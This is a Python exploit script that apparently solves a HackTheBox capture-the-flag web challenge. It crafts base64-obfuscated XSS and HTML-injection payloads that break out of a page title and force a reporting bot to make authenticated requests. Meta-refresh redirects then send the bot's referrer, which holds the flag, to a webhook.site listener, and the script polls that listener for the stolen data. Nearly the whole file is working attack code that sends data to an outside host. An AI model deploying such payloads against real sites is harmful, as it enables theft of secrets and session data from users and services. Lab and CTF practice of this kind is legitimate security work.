#!/usr/bin/env python3
import argparse
import base64
import json
import re
import time
import urllib.parse
import urllib.request


UA = {
    "User-Agent": "Mozilla/5.0",
    "Accept": "application/json",
}


def http(url, data=None, headers=None, method=None):
    req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    with urllib.request.urlopen(req, timeout=20) as r:
        return r.read().decode("utf-8", "replace")


def b64(text: str) -> str:
    return base64.b64encode(text.encode()).decode()


def enc(text: str) -> str:
    return urllib.parse.quote(text, safe="")


def mk_secret(code: str) -> str:
    return "$`+" + code + "//"


def fire(target: str, secret: str) -> None:
    body = urllib.parse.urlencode({"path": "postcard?secret=" + enc(secret)}).encode()
    http(
        target.rstrip("/") + "/report",
        data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )


def variant_referer(listener: str) -> str:
    payload = (
        '</title><meta name="referrer" content="unsafe-url">'
        f'<meta http-equiv="refresh" content="0;url={listener}/A">'
    )
    code = (
        "fetch(`/report`,{method:`POST`,"
        "headers:{[`x-carta-auth-key`]:atob(`" + b64(payload) + "`),"
        "[`content-type`]:`application/x-www-form-urlencoded`},body:`path=/`})"
    )
    return mk_secret(code)


def variant_two_hop(listener: str) -> str:
    second = mk_secret(
        "(location=atob(`"
        + b64(listener + "/B?f=")
        + "`)+encodeURIComponent(document.referrer))"
    )
    hop = "/postcard?secret=" + enc(second)
    payload = f'</title><meta http-equiv="refresh" content="0;url={hop}">'
    code = (
        "fetch(`/report`,{method:`POST`,"
        "headers:{[`x-carta-auth-key`]:atob(`" + b64(payload) + "`),"
        "[`content-type`]:`application/x-www-form-urlencoded`},body:`path=/`})"
    )
    return mk_secret(code)


def new_token() -> str:
    body = http(
        "https://webhook.site/token",
        data=b"{}",
        headers={**UA, "Content-Type": "application/json"},
        method="POST",
    )
    return json.loads(body)["uuid"]


def find_flag(blob: str):
    for _ in range(4):
        m = re.search(r"HTB\{[^}\s\"']{1,200}\}", blob)
        if m:
            return m.group(0)
        blob = urllib.parse.unquote(blob)
    return None


def poll(token: str, seconds: int = 120):
    url = f"https://webhook.site/token/{token}/requests?sorting=newest"
    deadline = time.time() + seconds
    while time.time() < deadline:
        try:
            data = json.loads(http(url, headers=UA)).get("data", [])
        except Exception:
            data = []
        flag = find_flag(json.dumps(data))
        if flag:
            return flag, data
        time.sleep(3)
    return None, data


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("target")
    parser.add_argument("--listener")
    parser.add_argument("--wait", type=int, default=120)
    args = parser.parse_args()

    listener = args.listener.rstrip("/") if args.listener else None
    token = None
    if listener:
        m = re.search(r"webhook\.site/([0-9a-f-]{36})", listener)
        token = m.group(1) if m else None
    else:
        token = new_token()
        listener = "https://webhook.site/" + token
        print(f"[+] listener: {listener}")

    variants = [
        ("referer", variant_referer(listener)),
        ("two-hop", variant_two_hop(listener)),
    ]
    for name, secret in variants:
        fire(args.target, secret)
        print(f"[+] fired {name}")
        time.sleep(2)

    if token:
        print("[*] waiting for bot...")
        flag, data = poll(token, args.wait)
        if flag:
            print(flag)
            return 0
        print(json.dumps(data, indent=2)[:4000])
        return 1

    print("[*] external listener used; inspect it manually")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
